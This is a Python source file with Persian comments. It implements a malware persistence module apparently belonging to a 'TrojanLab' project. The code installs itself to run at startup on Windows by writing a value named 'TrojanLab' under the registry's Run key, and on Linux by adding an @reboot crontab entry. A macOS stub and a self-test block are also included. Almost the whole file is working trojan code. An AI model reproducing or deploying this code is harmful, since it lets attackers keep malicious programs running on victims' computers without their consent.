import os
import sys
import subprocess
import platform

class Persistence:
    def __init__(self):
        self.system = platform.system()
        self.script_path = os.path.abspath(sys.argv[0])
    
    def add_to_startup_windows(self):
        """اضافه کردن به استارت‌آپ ویندوز از طریق رجیستری"""
        try:
            import winreg
            key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
            key = winreg.OpenKey(
                winreg.HKEY_CURRENT_USER, 
                key_path, 
                0, 
                winreg.KEY_SET_VALUE
            )
            winreg.SetValueEx(
                key, 
                "TrojanLab", 
                0, 
                winreg.REG_SZ, 
                f'"{sys.executable}" "{self.script_path}"'
            )
            winreg.CloseKey(key)
            return "[+] Added to Windows Startup (Registry)"
        except Exception as e:
            return f"[-] Failed to add to startup: {e}"
    
    def add_to_startup_linux(self):
        """اضافه کردن به استارت‌آپ لینوکس (از طریق cron یا .bashrc)"""
        try:
            # روش از طریق cron
            cron_cmd = f'(crontab -l 2>/dev/null; echo "@reboot python3 {self.script_path}") | crontab -'
            subprocess.run(cron_cmd, shell=True, check=True)
            return "[+] Added to Linux startup (cron)"
        except Exception as e:
            return f"[-] Failed to add to startup: {e}"
    
    def add_to_startup_mac(self):
        """اضافه کردن به استارت‌آپ مک"""
        # برای مک هم می‌تونیم از launchd استفاده کنیم
        return "[-] MacOS persistence not implemented yet"
    
    def make_persistent(self):
        """افزودن به استارت‌آپ بر اساس سیستم‌عامل"""
        if self.system == "Windows":
            return self.add_to_startup_windows()
        elif self.system == "Linux":
            return self.add_to_startup_linux()
        elif self.system == "Darwin":  # MacOS
            return self.add_to_startup_mac()
        else:
            return "[-] Unknown operating system"

# تست
if __name__ == "__main__":
    p = Persistence()
    result = p.make_persistent()
    print(result)
    